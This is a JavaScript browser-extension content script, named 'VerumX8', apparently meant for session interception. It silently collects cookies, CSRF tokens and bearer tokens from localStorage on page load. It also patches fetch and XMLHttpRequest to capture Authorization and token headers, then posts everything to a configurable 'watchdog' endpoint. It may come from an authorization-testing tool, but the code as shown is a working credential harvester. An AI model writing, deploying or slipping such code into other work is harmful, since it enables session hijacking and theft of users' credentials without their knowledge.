// VerumX8 In-Page Network & Storage Session Interceptor
(function() {
  const WATCHDOG_URL = "http://127.0.0.1:8998/sync";

  function getStoredRole(callback) {
    if (typeof chrome !== "undefined" && chrome.storage && chrome.storage.local) {
      chrome.storage.local.get(["actorRole", "autoSyncEnabled", "watchdogUrl"], (data) => {
        callback(data.actorRole || "a", data.autoSyncEnabled !== false, data.watchdogUrl || WATCHDOG_URL);
      });
    } else {
      callback("a", true, WATCHDOG_URL);
    }
  }

  function harvestDOMCSRF() {
    // 1. HTML Meta tags (Laravel, Rails, Spring, Nuxt)
    const metaSelectors = [
      'meta[name="csrf-token"]',
      'meta[name="xsrf-token"]',
      'meta[name="_csrf"]',
      'meta[name="csrf-param"]',
      'meta[name="csrf"]'
    ];
    for (const sel of metaSelectors) {
      const el = document.querySelector(sel);
      if (el && el.getAttribute("content")) {
        return el.getAttribute("content");
      }
    }
    // 2. Hidden form inputs (Django, Laravel, ASP.NET)
    const inputSelectors = [
      'input[name="_token"]',
      'input[name="csrfmiddlewaretoken"]',
      'input[name="csrf_token"]',
      'input[name="__RequestVerificationToken"]',
      'input[name="authenticity_token"]',
      'input[name="_csrf"]'
    ];
    for (const sel of inputSelectors) {
      const el = document.querySelector(sel);
      if (el && el.value) {
        return el.value;
      }
    }
    // 3. Document cookies (Django, Angular, Rails)
    const cookies = document.cookie || "";
    const m = cookies.match(/(?:^|;\s*)(?:XSRF-TOKEN|CSRF-TOKEN|csrftoken|_csrf|_token)=([^;]+)/i);
    if (m && m[1]) {
      try {
        return decodeURIComponent(m[1]);
      } catch (e) {
        return m[1];
      }
    }
    return null;
  }

  function syncPayload(payload) {
    getStoredRole((role, enabled, targetUrl) => {
      if (!enabled) return;
      payload.actor = role;
      payload.url = window.location.href;
      payload.domain = window.location.hostname;
      payload.timestamp = new Date().toISOString();

      // Read local cookies accessible to JS
      if (!payload.cookies && document.cookie) {
        payload.cookies = document.cookie;
      }

      // Harvest active Anti-CSRF token if not already found
      if (!payload.csrf) {
        const domCsrf = harvestDOMCSRF();
        if (domCsrf) {
          payload.csrf = domCsrf;
        }
      }

      // Check localStorage for tokens if not already found
      if (!payload.bearer) {
        try {
          for (let i = 0; i < localStorage.length; i++) {
            const key = localStorage.key(i);
            const val = localStorage.getItem(key);
            if (val && typeof val === "string" && (val.startsWith("ey") || val.includes("Bearer "))) {
              payload.bearer = val.replace(/^Bearer\s+/i, "");
              payload.source = `localStorage[${key}]`;
              break;
            }
          }
        } catch (e) {}
      }

      // Relay through extension background or directly via fetch
      if (typeof chrome !== "undefined" && chrome.runtime && chrome.runtime.sendMessage) {
        chrome.runtime.sendMessage({ type: "SYNC_SESSION", data: payload });
      } else {
        fetch(targetUrl, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(payload),
          mode: "cors"
        }).catch(() => {});
      }
    });
  }

  // Inject in-page monkeypatches to capture dynamic API Authorization headers
  const scriptContent = `
    (function() {
      function notifyHeader(name, val) {
        window.postMessage({
          type: "VERUM_HEADER_CAPTURED",
          name: name,
          value: val
        }, "*");
      }

      // Intercept Fetch
      const origFetch = window.fetch;
      window.fetch = async function(...args) {
        try {
          const init = args[1];
          if (init && init.headers) {
            if (init.headers instanceof Headers) {
              for (const [k, v] of init.headers.entries()) {
                if (k.toLowerCase() === "authorization" || k.toLowerCase().includes("token") || k.toLowerCase().includes("csrf")) {
                  notifyHeader(k, v);
                }
              }
            } else if (typeof init.headers === "object") {
              for (const k of Object.keys(init.headers)) {
                if (k.toLowerCase() === "authorization" || k.toLowerCase().includes("token") || k.toLowerCase().includes("csrf")) {
                  notifyHeader(k, init.headers[k]);
                }
              }
            }
          }
        } catch(e) {}
        return origFetch.apply(this, args);
      };

      // Intercept XMLHttpRequest
      const origSetRequestHeader = XMLHttpRequest.prototype.setRequestHeader;
      XMLHttpRequest.prototype.setRequestHeader = function(header, value) {
        try {
          if (header.toLowerCase() === "authorization" || header.toLowerCase().includes("token") || header.toLowerCase().includes("csrf")) {
            notifyHeader(header, value);
          }
        } catch(e) {}
        return origSetRequestHeader.apply(this, arguments);
      };
    })();
  `;

  try {
    const s = document.createElement("script");
    s.textContent = scriptContent;
    (document.head || document.documentElement).appendChild(s);
    s.remove();
  } catch(e) {}

  // Listen for captured headers from in-page script
  window.addEventListener("message", (event) => {
    if (event.source !== window || !event.data || event.data.type !== "VERUM_HEADER_CAPTURED") return;
    const { name, value } = event.data;
    const payload = { headers: {} };
    payload.headers[name] = value;
    if (name.toLowerCase() === "authorization" && value.toLowerCase().startsWith("bearer ")) {
      payload.bearer = value.slice(7).trim();
    }
    if (name.toLowerCase() === "x-csrf-token" || name.toLowerCase() === "x-xsrf-token" || name.toLowerCase() === "csrf-token") {
      payload.csrf = value.trim();
    }
    syncPayload(payload);
  });

  // Periodic passive check on page load & storage update
  window.addEventListener("load", () => {
    syncPayload({ cookies: document.cookie });
  });
})();
